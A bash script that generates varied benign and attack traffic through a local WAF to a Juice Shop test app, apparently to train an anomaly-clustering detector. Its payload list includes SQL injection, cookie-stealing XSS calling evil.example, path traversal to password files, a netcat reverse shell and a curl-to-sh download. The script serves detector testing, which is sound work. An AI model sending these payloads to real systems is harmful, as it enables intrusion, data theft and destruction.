#!/usr/bin/env bash
# Sends varied benign Juice Shop traffic and varied attacks through the WAF.
#
# Variety is the point: a request's position in latent space is a function of
# its features (length, entropy, n-gram stats, character ratios, method), so
# identical requests land on the same dot. Varied requests spread into a
# cluster; varied attacks scatter.
#
# Benign requests carry the LatentGuard-Crawler/1.0 user agent so that
# `train_hdbscan --augment-mongo` learns from them and never from attacks.
#
#   BENIGN=300 ATTACKS=40 bash generate_traffic.sh
#   MODE=benign bash generate_traffic.sh      # only benign
#   MODE=attack bash generate_traffic.sh      # only attacks

WAF="${WAF:-http://localhost:8080}"
BENIGN="${BENIGN:-300}"
ATTACKS="${ATTACKS:-40}"
MODE="${MODE:-both}"
UA="LatentGuard-Crawler/1.0"
PARALLEL=12

WORDS=(apple banana lemon melon cherry orange mango juice smoothie organic
  green fresh raspberry strawberry quince eggfruit carrot beetroot kiwi lime
  sweet cold pressed bottle pack fruit drink sugarfree vegan premium classic)
IMAGES=(apple_juice apple_pressings banana_juice carrot_juice eggfruit_juice
  fruit_press green_smoothie lemon_juice melon_bike orange_juice permafrost
  quince raspberry_juice sticker undefined 3d_keychain)
SORTS=(name price -price created)
STATIC=(/rest/user/whoami /api/Quantitys /rest/admin/application-version
  /rest/admin/application-configuration /api/Challenges /rest/languages
  /api/SecurityQuestions /rest/captcha /api/Deliverys /api/Recycles
  /rest/memories /api/Complaints)

rand() { echo $((RANDOM % $1)); }
words() { local n=$1 out=""; for _ in $(seq 1 "$n"); do out+="${WORDS[$(rand ${#WORDS[@]})]} "; done; echo "${out% }"; }

# Weighted like a real shop's traffic so the benign cluster has a dense core
# (everyday browsing) that thins out toward the edges (rarer actions).
benign_one() {
  local c=(curl -s -o /dev/null --max-time 10 -A "$UA")
  local r=$(rand 100)
  if   [ "$r" -lt 18 ]; then "${c[@]}" -G --data-urlencode "q=$(words $((1 + $(rand 5))))" "$WAF/rest/products/search"
  elif [ "$r" -lt 34 ]; then "${c[@]}" "$WAF/api/Products/$((1 + $(rand 60)))"
  elif [ "$r" -lt 48 ]; then "${c[@]}" "$WAF/assets/public/images/products/${IMAGES[$(rand ${#IMAGES[@]})]}.jpg"
  elif [ "$r" -lt 60 ]; then "${c[@]}" -G --data-urlencode "page=$((1 + $(rand 9)))" --data-urlencode "limit=$((5 * (1 + $(rand 10))))" \
                               --data-urlencode "sort=${SORTS[$(rand ${#SORTS[@]})]}" "$WAF/api/Products"
  elif [ "$r" -lt 70 ]; then "${c[@]}" "$WAF${STATIC[$(rand ${#STATIC[@]})]}"
  elif [ "$r" -lt 78 ]; then "${c[@]}" "$WAF/rest/products/$((1 + $(rand 60)))/reviews"
  elif [ "$r" -lt 85 ]; then "${c[@]}" "$WAF/rest/basket/$((1 + $(rand 40)))"
  elif [ "$r" -lt 90 ]; then "${c[@]}" "$WAF/rest/track-order/$(printf '%04x-%08x' $RANDOM $((RANDOM * RANDOM)))"
  elif [ "$r" -lt 94 ]; then "${c[@]}" -X POST -H 'Content-Type: application/json' "$WAF/api/BasketItems" \
                               -d "{\"ProductId\":$((1 + $(rand 40))),\"BasketId\":$((1 + $(rand 20))),\"quantity\":$((1 + $(rand 5)))}"
  elif [ "$r" -lt 97 ]; then "${c[@]}" -X POST -H 'Content-Type: application/json' "$WAF/rest/user/login" \
                               -d "{\"email\":\"$(words 1)$(rand 999)@juice-sh.op\",\"password\":\"$(words 1)$(rand 99999)\"}"
  else                       "${c[@]}" -X POST -H 'Content-Type: application/json' "$WAF/api/Feedbacks" \
                               -d "{\"comment\":\"$(words $((3 + $(rand 8))))\",\"rating\":$((1 + $(rand 5)))}"
  fi
}

ATTACK_PAYLOADS=(
  "')) UNION SELECT id,email,password,'4','5','6','7','8','9' FROM Users--"
  "1' OR '1'='1"
  "1 OR 1=1--"
  "admin'--"
  "1; DROP TABLE Users;--"
  "' UNION SELECT NULL,sqlite_version(),NULL--"
  "1' AND SLEEP(5)--"
  "<script>alert(document.cookie)</script>"
  "<iframe src=javascript:alert('xss')>"
  "<img src=x onerror=alert(1)>"
  "\"><svg/onload=fetch('//evil.example/'+document.cookie)>"
  "javascript:alert(String.fromCharCode(88,83,83))"
  "../../../../etc/passwd"
  "..%2f..%2f..%2fetc%2fshadow"
  "....//....//....//windows/win.ini"
  ";cat /etc/shadow;"
  "| nc -e /bin/sh 10.0.0.1 4444"
  "\$(curl http://evil.example/x.sh | sh)"
  "{{7*7}}\${7*7}<%= 7*7 %>"
  "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>"
)
ATTACK_TARGETS=(/rest/products/search:q /api/Users:id /search:q /api/file:name /api/Products:q /rest/track-order:id)

attack_one() {
  local p="${ATTACK_PAYLOADS[$(rand ${#ATTACK_PAYLOADS[@]})]}"
  local t="${ATTACK_TARGETS[$(rand ${#ATTACK_TARGETS[@]})]}"
  local c=(curl -s -o /dev/null --max-time 10)
  case $(rand 3) in
    0|1) "${c[@]}" -G --data-urlencode "${t#*:}=$p" "$WAF${t%%:*}" ;;
    2) "${c[@]}" -X POST -H 'Content-Type: application/json' "$WAF/rest/user/login" \
         --data-binary "{\"email\":\"$p\",\"password\":\"$(rand 99999)\"}" ;;
  esac
}

run() {  # run <count> <fn> <marker>
  local n=$1 fn=$2 mark=$3 i=0
  while [ "$i" -lt "$n" ]; do
    for _ in $(seq 1 $PARALLEL); do
      [ "$i" -ge "$n" ] && break
      "$fn" & i=$((i + 1))
    done
    wait
    printf '%s' "$mark"
  done
  echo ""
}

if [ "$MODE" != "attack" ]; then echo "benign x$BENIGN -> $WAF"; run "$BENIGN" benign_one .; fi
if [ "$MODE" != "benign" ]; then echo "attacks x$ATTACKS -> $WAF"; run "$ATTACKS" attack_one '!'; fi
echo "done"
